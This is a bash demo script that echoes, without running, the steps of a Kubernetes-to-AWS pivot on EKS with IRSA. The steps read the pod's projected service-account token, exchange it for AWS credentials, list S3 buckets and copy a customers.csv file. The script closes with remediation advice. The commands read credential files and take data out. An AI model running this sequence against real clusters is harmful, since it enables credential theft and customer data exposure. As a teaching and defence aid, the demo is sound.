#!/usr/bin/env bash
echo "=== Service Account Token to Cloud Pivot ==="
echo ""
echo "This demo targets EKS with IRSA (IAM Roles for Service Accounts)."
echo ""
echo "--- Step 1: Check for IRSA token inside a pod ---"
echo "ls /var/run/secrets/eks.amazonaws.com/serviceaccount/"
echo "env | grep AWS"
echo ""
echo "--- Step 2: Read the projected token ---"
echo 'TOKEN=$(cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token)'
echo 'echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | jq .'
echo ""
echo "--- Step 3: Exchange for AWS credentials ---"
echo 'aws sts assume-role-with-web-identity \'
echo '  --role-arn "$AWS_ROLE_ARN" \'
echo '  --role-session-name compromised \'
echo '  --web-identity-token "$TOKEN"'
echo ""
echo "--- Step 4: Use the AWS credentials ---"
echo "aws s3 ls"
echo "aws s3 cp s3://company-data/customers.csv ."
echo ""
echo "--- Remediation ---"
echo "1. Scope IAM roles to minimum permissions"
echo "2. Restrict trust policy to specific namespace/SA"
echo "3. Enable CloudTrail alerting on AssumeRoleWithWebIdentity"
